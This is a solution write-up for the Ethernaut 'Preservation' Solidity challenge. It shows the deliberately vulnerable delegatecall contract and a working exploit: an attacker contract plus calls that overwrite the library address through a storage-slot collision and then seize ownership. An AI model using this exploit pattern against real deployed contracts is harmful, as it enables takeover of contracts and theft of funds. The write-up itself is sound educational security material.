# Preservation
This contract utilizes a library to store two different times for two different timezones. The constructor creates two instances of the library for each time to be stored.

The goal of this level is for you to claim ownership of the instance you are given.

Things that might help
- Look into Solidity's documentation on the delegatecall low level function, how it works, how it can be used to delegate operations to on-chain. libraries, and what implications it has on execution scope.
- Understanding what it means for delegatecall to be context-preserving.
- Understanding how storage variables are stored and accessed.
- Understanding how casting works between different data types.

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

contract Preservation {
    // public library contracts
    address public timeZone1Library;
    address public timeZone2Library;
    address public owner;
    uint256 storedTime;
    // Sets the function signature for delegatecall
    bytes4 constant setTimeSignature = bytes4(keccak256("setTime(uint256)"));

    constructor(address _timeZone1LibraryAddress, address _timeZone2LibraryAddress) {
        timeZone1Library = _timeZone1LibraryAddress;
        timeZone2Library = _timeZone2LibraryAddress;
        owner = msg.sender;
    }

    // set the time for timezone 1
    function setFirstTime(uint256 _timeStamp) public {
        timeZone1Library.delegatecall(abi.encodePacked(setTimeSignature, _timeStamp));
    }

    // set the time for timezone 2
    function setSecondTime(uint256 _timeStamp) public {
        timeZone2Library.delegatecall(abi.encodePacked(setTimeSignature, _timeStamp));
    }
}

// Simple library contract to set the time
contract LibraryContract {
    // stores a timestamp
    uint256 storedTime;

    function setTime(uint256 _time) public {
        storedTime = _time;
    }
}
```

## Solution
Findings:
1. Unmatched storage slot between proxy & implementation
  - [LibraryContract]: slot 0 = time
  - [Preservation]: slot 0 = contract address
2. [LibraryContract] `setTime` can be used to register our attacker contract as timeZone1Library
  - [Preservation]: call [LibraryContract] `setFirstTime` to change timeZone1Library 

Solutions:
0. Create & deploy attacker contract to sepolia
  ```solidity
  contract Attack {
    uint256 public dummySlot0;
    uint256 public dummySlot1;
    address public owner;

    fallback() external payable {
        owner = msg.sender;
    }

    receive() external payable {
        owner = msg.sender;
    }
  }
  ```
1. copy the attackerContract address: `0x0c28E69d51efe131A8C1921Db14c50e7D73D58B1`
2. cast attackerContract address to uit256
  - output = 69420008416836204744862931190815088308976965809
  ```bashrc
  cast to-dec 0x0c28E69d51efe131A8C1921Db14c50e7D73D58B1
  ```
3. Change the `timeZone1Library` to our attacker contract
  - [Preservation] call `setFirstTime("uint256(attackerContract)")`
  ```javascript
    // override timeZone1Library
    await contract.setFirstTime("69420008416836204744862931190815088308976965809")
    // check
    await contract.timeZone1Library()
    // success; 0x0c28E69d51efe131A8C1921Db14c50e7D73D58B1 = 0x0c28E69d51efe131A8C1921Db14c50e7D73D58B1
  ```
4. Change the owner via attacker contract fallback
  - In this case, we utilize attacker fallback to update slot-2
  - [Preservation] call `setFirstTime(uint256(attackerContract))`
  ```javascript
    // call fallback on our attacker contract
    await contract.setFirstTime("69420008416836204744862931190815088308976965809")
    // check
    await contract.owner()
  ```
